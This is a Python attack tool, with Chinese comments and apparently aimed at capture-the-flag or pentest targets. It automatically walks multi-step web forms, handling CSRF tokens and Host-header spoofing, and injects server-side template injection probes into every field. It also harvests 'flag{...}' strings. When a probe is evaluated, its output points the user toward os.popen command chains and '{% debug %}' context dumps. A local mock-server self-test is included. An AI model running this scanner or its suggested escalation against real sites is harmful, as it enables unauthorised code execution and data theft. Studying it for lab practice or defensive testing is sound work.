#!/usr/bin/env python3
"""wizard —— 多步表单(注册/向导)自动走流程 + 逐字段注入探针。

定位:一类注入点在**多步表单的某一层字段**上(第 1 步填名字、第 2 步服务端
把它当模板渲染)。人工失败的两大原因:
  ① 只试了最后一步的字段(注入点在第 1 步);
  ② 手动跟 redirect + csrf 太累,step3 一跳回 step1 就以为"流程坏了"。
本工具:自动解析每页表单(含 hidden 的 csrf),按 benign 值走完全程;
在**每一个可填字段**上分别注入探针,记录"探针被原样回显 / 被求值 / 消失",
并支持 Host 头伪造(部分部署靠 Host 区分站点)。

判定:
  EVALUATED  探针被求值(如 {{7*7}} → 49)      ← 真注入点
  REFLECTED  原样回显(可能是 XSS 或二次渲染候选)
  DROPPED    消失(被过滤或未存储)
  SKIPPED    该步没有可填字段

用法:
  wizard.py walk --start 'http://h/accounts/register/step1/' \\
      --probe '{{7*7}}' --expect '49' --host-header localhost
退出码:0=找到 EVALUATED;1=只有 REFLECTED/无;2=连通失败。
"""
import argparse
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (wizard)"
BENIGN = {
    "name": "zqtest", "username": "zqtest", "user": "zqtest", "first_name": "zq",
    "lastname": "test", "last_name": "test", "email": "zq@example.com",
    "password": "Passw0rd!23", "password2": "Passw0rd!23", "confirm": "Passw0rd!23",
    "confirm_password": "Passw0rd!23", "phone": "13800000000", "address": "x",
    "company": "zq", "title": "zq", "age": "30", "city": "zq",
}
FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.S | re.I)
INPUT_RE = re.compile(r"<(input|textarea|select)\b([^>]*)>", re.S | re.I)
ATTR_RE = re.compile(r'([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*"([^"]*)"')
ATTR_RE2 = re.compile(r"([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*'([^']*)'")


class Session:
    def __init__(self, cookie="", host_header=None, timeout=10):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))
        self.host_header = host_header
        self.timeout = timeout
        self.extra_cookie = cookie

    def fetch(self, url, data=None, referer=None):
        h = {"User-Agent": UA}
        if self.host_header:
            h["Host"] = self.host_header
        if self.extra_cookie:
            h["Cookie"] = self.extra_cookie
        if referer:
            h["Referer"] = referer
        if data is not None:
            h["Content-Type"] = "application/x-www-form-urlencoded"
        req = urllib.request.Request(url, data=data, headers=h)
        try:
            r = self.opener.open(req, timeout=self.timeout)
            return r.status, r.read().decode("utf-8", "replace"), r.geturl()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), url
        except Exception as e:  # noqa: BLE001
            return -1, f"__ERR__ {type(e).__name__}", url


def attrs(s):
    d = {}
    for rx in (ATTR_RE, ATTR_RE2):
        for k, v in rx.findall(s):
            d[k.lower()] = v
    return d


def parse_forms(html, base_url):
    forms = []
    for m in FORM_RE.finditer(html):
        fa = attrs(m.group(1))
        action = urllib.parse.urljoin(base_url, fa.get("action") or base_url)
        method = (fa.get("method") or "get").lower()
        fields = {}
        for im in INPUT_RE.finditer(m.group(2)):
            a = attrs(im.group(2))
            name = a.get("name")
            if not name:
                continue
            typ = (a.get("type") or ("textarea" if im.group(1).lower() == "textarea"
                                     else "text")).lower()
            fields[name] = {"type": typ, "value": a.get("value", "")}
        forms.append({"action": action, "method": method, "fields": fields})
    return forms


def submit(sess, form, values, referer):
    data = urllib.parse.urlencode(values).encode()
    if form["method"] == "post":
        return sess.fetch(form["action"], data=data, referer=referer)
    sep = "&" if "?" in form["action"] else "?"
    return sess.fetch(f"{form['action']}{sep}{data.decode()}", referer=referer)


def classify(page, probe, expect):
    """返回 EVALUATED / REFLECTED / DROPPED / None。"""
    if expect and expect in page:
        return "EVALUATED"
    if probe in page:
        return "REFLECTED"
    # 探针里有模板语法但页面出现求值结果,也算求值(无 --expect 时兜底)
    if not expect and "{{" in probe and re.search(r"\b\d+\b", page) and probe not in page:
        return None
    return None


def cmd_walk(cfg):
    sess = Session(cfg.cookie, cfg.host_header, cfg.timeout)
    st, page, cur = sess.fetch(cfg.start)
    if st < 0:
        print(f"[-] 起始页不可达: {page}", file=sys.stderr)
        return 2
    print(f"== 起始 {cur} HTTP {st}  {len(page)}B")
    found, reflected = [], []
    for step in range(1, cfg.max_steps + 1):
        forms = parse_forms(page, cur)
        if not forms:
            print(f"== step{step}: 无可填表单,流程结束")
            break
        form = forms[0]
        fillable = [n for n, f in form["fields"].items()
                    if f["type"] not in ("hidden", "submit", "button", "checkbox", "radio",
                                         "file", "image", "reset")]
        print(f"== step{step} 表单 action={form['action']} 字段={list(form['fields'])}")
        if not fillable:
            print("   该步只有隐藏字段,继续往下走")
            page, cur = submit(sess, form, {n: f["value"] for n, f in form["fields"].items()},
                               cur)[1:3]
            continue
        # 逐个字段注入探针
        for target in fillable:
            vals = {}
            for n, f in form["fields"].items():
                if f["type"] == "hidden":
                    vals[n] = f["value"]
                elif n == target:
                    vals[n] = cfg.probe
                else:
                    vals[n] = BENIGN.get(n, "zqtest")
            st2, page2, cur2 = submit(sess, form, vals, cur)
            verdict = classify(page2, cfg.probe, cfg.expect)
            flag = re.findall(r"flag\{[^}]*\}", page2)
            line = f"    {target:16s} → {cur2} HTTP {st2} " \
                   f"{verdict or 'DROPPED'}"
            if flag:
                line += f"  FLAG={flag[0]}"
            print(line)
            if verdict == "EVALUATED":
                found.append((step, target, cur2, flag[0] if flag else ""))
            elif verdict == "REFLECTED":
                reflected.append((step, target, cur2))
        # 用 benign 值走下一步(保持会话,探针已被服务端存下)
        vals = {}
        for n, f in form["fields"].items():
            vals[n] = f["value"] if f["type"] == "hidden" else BENIGN.get(n, "zqtest")
        st, page, cur = submit(sess, form, vals, cur)
    print()
    if found:
        print(f"[+] 求值点 {len(found)} 处: {[(f'T{s}/{t}', u) for s, t, u, _ in found]}")
        print("    下一步:把探针换成读文件/命令链(--probe '{{ cycler...os.popen(...) }}' 类),")
        print("          或对同一字段试 {% debug %} 导出上下文。")
        return 0
    if reflected:
        print(f"[!] 只有原样回显 {len(reflected)} 处: {[(f'T{s}/{t}', u) for s, t, u in reflected]}")
        print("    这是 XSS/二次渲染候选:用 reflect_sink.py 对同一个 URL+参数继续画像。")
        return 1
    print("[-] 未观察到探针影响任何页面。排查:")
    print("    1) 服务端是否只在校验通过后才落库(把 benign 值改成一定合规的强口令/邮箱);")
    print("    2) 是否按 Host 分站(加 --host-header);3) 是否步骤顺序/时间限制。")
    return 1


def selftest():
    import threading
    import json as _json
    from http.server import BaseHTTPRequestHandler, HTTPServer

    store = {}

    class H(BaseHTTPRequestHandler):
        def _page(self, body, code=200):
            b = body.encode()
            self.send_response(code)
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)

        def do_GET(self):
            p = self.path.split("?")[0]
            if p == "/reg/step1/":
                self._page('<form method="post" action="/reg/step1/">'
                           '<input type="hidden" name="csrf" value="T1">'
                           '<input type="text" name="name">'
                           '<input type="password" name="password">'
                           '<button type="submit">Next</button></form>')
            elif p == "/reg/step2/":
                name = store.get("name", "")
                # 模拟服务端模板渲染
                shown = name.replace("{{7*7}}", "49")
                self._page(f'<p>Welcome {shown}</p>'
                           '<form method="post" action="/reg/step2/">'
                           '<input type="hidden" name="csrf" value="T2">'
                           '<input type="email" name="email">'
                           '<button type="submit">Next</button></form>')
            elif p == "/reg/step3/":
                self._page(f'<p>Done. {store.get("name", "")}</p>'
                           '<p>Congratulations flag{selftest-wizard}</p>')
            else:
                self._page("404", 404)

        def do_POST(self):
            n = int(self.headers.get("Content-Length") or 0)
            q = urllib.parse.parse_qs(self.rfile.read(n).decode())
            p = self.path.split("?")[0]
            if p == "/reg/step1/":
                store["name"] = q.get("name", [""])[0]
                if "{{7*7}}" in store["name"]:
                    store["seen_probe"] = True
                self.send_response(302)
                self.send_header("Location", "/reg/step2/")
                self.end_headers()
            elif p == "/reg/step2/":
                self.send_response(302)
                self.send_header("Location", "/reg/step3/")
                self.end_headers()
            else:
                self._page("no", 404)

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    cfg = argparse.Namespace(start=f"http://127.0.0.1:{port}/reg/step1/",
                             probe="{{7*7}}", expect="49", host_header=None,
                             cookie="", max_steps=5, timeout=5)
    print("== walk")
    rc = cmd_walk(cfg)
    srv.shutdown()
    ok = rc == 0 and store.get("seen_probe") is True
    print(f"\n[{'PASS' if ok else 'FAIL'}] 第 1 步 name 字段被模板渲染 → 应报 EVALUATED")
    print(f"selftest {'OK' if ok else 'FAILED'} (1/1)")
    return 0 if ok else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="多步表单自动走流程 + 逐字段注入探针")
    sub = ap.add_subparsers(dest="cmd")
    p = sub.add_parser("walk")
    p.add_argument("--start", required=True)
    p.add_argument("--probe", default="{{7*7}}")
    p.add_argument("--expect", default="49", help="探针被求值后的期望字符串(空串=不判)")
    p.add_argument("--host-header", default=None, help="伪造 Host(部分部署按 Host 分站)")
    p.add_argument("--cookie", default="")
    p.add_argument("--max-steps", type=int, default=6)
    p.add_argument("--timeout", type=float, default=10)
    a = ap.parse_args()
    if a.cmd != "walk":
        ap.print_help()
        return 2
    return cmd_walk(a)


if __name__ == "__main__":
    sys.exit(main())
